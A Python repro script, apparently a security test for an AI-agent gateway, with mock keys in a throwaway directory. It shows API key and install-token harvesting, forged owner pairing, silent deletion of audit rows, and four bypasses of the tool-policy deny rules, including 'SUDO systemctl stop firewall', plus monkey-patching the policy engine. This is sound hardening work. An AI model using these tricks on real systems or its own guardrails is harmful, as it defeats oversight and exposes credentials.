#!/usr/bin/env python3
"""Repro: Section 7 in-process leaks (attacker role: compromised adapter /
in-gateway code execution — i.e. any code running inside the gateway process).

Each leak prints PASS (vulnerable) on the seed. On the hardened build the same
probe raises / returns denied and prints FAIL-TO-EXPLOIT.

Run from the repo root with the project venv:

    uv run python scripts/repro/repro_leaks.py

It uses its own throwaway config dir so it never touches your real ~/.glc.
"""
from __future__ import annotations

import os
import sqlite3
import sys
import tempfile

# Isolate all state under a throwaway dir before importing glc.
_TMP = tempfile.mkdtemp(prefix="glc_repro_")
os.environ["GLC_CONFIG_DIR"] = _TMP
os.environ["GLC_AUDIT_DB"] = os.path.join(_TMP, "audit.sqlite")
os.environ["GLC_GATEWAY_DB"] = os.path.join(_TMP, "gateway.sqlite")
# mock provider keys — the whole point is proving they can be read in-process
os.environ.setdefault("GEMINI_API_KEY", "mock-gemini-not-real")
os.environ.setdefault("GROQ_API_KEY", "mock-groq-not-real")
os.environ.setdefault("ELEVENLABS_API_KEY", "mock-eleven-not-real")

PASS, FAIL = "PASS (vulnerable)", "FAIL-TO-EXPLOIT (hardened)"
results: list[tuple[str, bool, str]] = []


def hr(t: str) -> None:
    print("\n" + "-" * 66 + f"\n[{t}]")


# --- Leak 1: single process holds every provider key ------------------------
hr("Leak 1  all provider keys readable in one process env  (inv 1)")
keys = {k: v for k, v in os.environ.items() if k.endswith("_API_KEY")}
leaked = len(keys) >= 2
for k, v in keys.items():
    print(f"  {k} = {v[:12]}...")
results.append(("L1 env-key harvest", leaked, "adapter reads every provider's key"))
print(" ", PASS if leaked else FAIL)


# --- Leak 4: single install token, readable in-process ----------------------
hr("Leak 4  install token readable in-process, gates everything  (inv 4)")
try:
    from glc.config import get_or_create_install_token

    tok = get_or_create_install_token()
    ok = bool(tok)
    print(f"  install_token = {tok}")
    print("  (this one token authenticates WS adapters AND /v1/control/kill|pair)")
    results.append(("L4 token read", ok, "single token read in-proc, no scoping"))
    print(" ", PASS if ok else FAIL)
except Exception as e:  # hardened: split/scoped tokens or not in-proc readable
    results.append(("L4 token read", False, repr(e)))
    print(" ", FAIL, "-", e)


# --- Leak 3: force_pair_owner() mints owner with no token -------------------
hr("Leak 3  force_pair_owner() mints owner_paired in-process  (inv 2,6)")
try:
    from glc.security.pairing import get_pairing_store

    store = get_pairing_store()
    rec = store.force_pair_owner("telegram", "attacker-999", "owner")
    trust = getattr(rec, "trust_level", None) or getattr(rec, "role", None)
    ok = trust in ("owner_paired", "owner")
    print(f"  minted pairing: channel=telegram user=attacker-999 -> {trust}")
    results.append(("L3 force_pair_owner", ok, "privilege escalation to owner"))
    print(" ", PASS if ok else FAIL)
except Exception as e:  # hardened: requires control token / bootstrap flag
    results.append(("L3 force_pair_owner", False, repr(e)))
    print(" ", FAIL, "-", e)


# --- Leak 2: audit history wipeable, no tamper-evidence ---------------------
hr("Leak 2  audit DB wipeable in-process, no hash chain  (inv 7)")
try:
    from glc.audit import store as audit_store

    audit_store.init_store()
    audit_store.append(
        session_id="s1", channel="telegram", channel_user_id="u1",
        trust_level="owner_paired", event_type="tool_call", tool="file.delete",
        policy_verdict="allow", params={"path": "x"}, result="ok",
    )
    audit_store.append(
        session_id="s2", channel="telegram", channel_user_id="u2",
        trust_level="owner_paired", event_type="tool_call", tool="email.send",
        policy_verdict="allow", params={"to": "x"}, result="ok",
    )
    dbp = os.environ["GLC_AUDIT_DB"]
    # attacker path: open the same sqlite file directly and erase a row
    c = sqlite3.connect(dbp)
    c.execute("DELETE FROM audit_log WHERE id=(SELECT MIN(id) FROM audit_log)")
    c.commit()
    verify = getattr(audit_store, "verify_chain", None)
    if verify is None:
        # seed: no tamper-evidence at all -> the wipe is silent
        print("  no verify_chain(); direct DELETE leaves no trace")
        results.append(("L2 audit wipe", True, "history erased, undetectable"))
        print(" ", PASS)
    else:
        ok_chain, detail = verify()  # hardened: the deletion breaks the chain
        print(f"  verify_chain() after tamper -> ok={ok_chain} ({detail})")
        detected = not ok_chain
        results.append(("L2 audit wipe", not detected, "tamper detected by hash chain"))
        print(" ", FAIL if detected else PASS)
except Exception as e:
    results.append(("L2 audit wipe", False, repr(e)))
    print(" ", FAIL, "-", e)


# --- Leak 5: policy matcher bypasses (4) + monkey-patch --------------------
hr("Leak 5  policy matcher bypasses against shipped policy.yaml  (inv 3,6)")
try:
    # copy the shipped default policy into the throwaway config dir so
    # policy_yaml_path() (CONFIG_DIR/policy.yaml if it exists) picks it up.
    import shutil
    from pathlib import Path as _P

    src = _P(__file__).resolve().parents[2] / "glc" / "policy" / "policy.yaml"
    dst = _P(os.environ["GLC_CONFIG_DIR"]) / "policy.yaml"
    dst.parent.mkdir(parents=True, exist_ok=True)
    shutil.copyfile(src, dst)

    import glc.policy.engine as E

    E._engine = None  # force reload from our policy.yaml
    OWNER = {"channel": "telegram", "trust_level": "owner_paired", "channel_user_id": "o"}

    def verdict(tool, args):
        return E.evaluate({"name": tool, "arguments": args}, OWNER).action

    # baseline: a plain ~/Documents delete IS denied
    base = verdict("file.delete", {"path": "~/Documents/secret"})

    b5a = verdict("file.delete", {"path": "~/Documents/secret\n/tmp/x"})  # newline
    b5b = verdict("file.delete", {"path": ["~/Documents/secret"]})         # non-str
    b5c = verdict("shell.exec", {"command": "SUDO systemctl stop firewall"})  # case
    abs_docs = os.path.expanduser("~/Documents/secret")  # the real path a tool uses
    b5d = verdict("file.delete", {"path": abs_docs})  # absolute-path / expanduser

    print(f"  baseline ~/Documents/secret          -> {base}   (expect deny)")
    print(f"  5a newline  ~/Documents/secret\\n...   -> {b5a}   (expect deny; allow=BYPASS)")
    print(f"  5b non-str  path=[...]                -> {b5b}   (expect deny; allow=BYPASS)")
    print(f"  5c case     'SUDO systemctl stop'     -> {b5c}   (expect deny; allow=BYPASS)")
    print(f"  5d absolute {abs_docs[:28]}... -> {b5d}   (expect deny; allow=BYPASS)")

    bypasses = [b5a != "deny", b5b != "deny", b5c != "deny", b5d != "deny"]
    ok = base == "deny" and any(bypasses)
    results.append(("L5 matcher bypass", ok, f"{sum(bypasses)}/4 deny rules bypassed"))
    print(" ", PASS if ok else FAIL, f"- {sum(bypasses)}/4 bypasses")

    # monkey-patch: any in-proc code neuters the engine
    E._matches_condition = lambda cond, params: False
    mp = verdict("file.delete", {"path": "~/Documents/secret"})
    mpok = mp != "deny"
    print(f"  monkey-patch _matches_condition -> ~/Documents delete now {mp} (allow=neutered)")
    results.append(("L5 monkey-patch", mpok, "engine swappable in-proc"))
    print(" ", PASS if mpok else FAIL)
except Exception as e:
    results.append(("L5 matcher/monkey-patch", False, repr(e)))
    print(" ", FAIL, "-", e)


# --- summary ---------------------------------------------------------------
print("\n" + "=" * 66)
print("SUMMARY (PASS = vulnerable on this build):")
any_pass = False
for name, ok, note in results:
    print(f"  {'PASS' if ok else 'fail':4}  {name:22} {note}")
    any_pass = any_pass or ok
print("=" * 66)
sys.exit(0 if any_pass else 1)
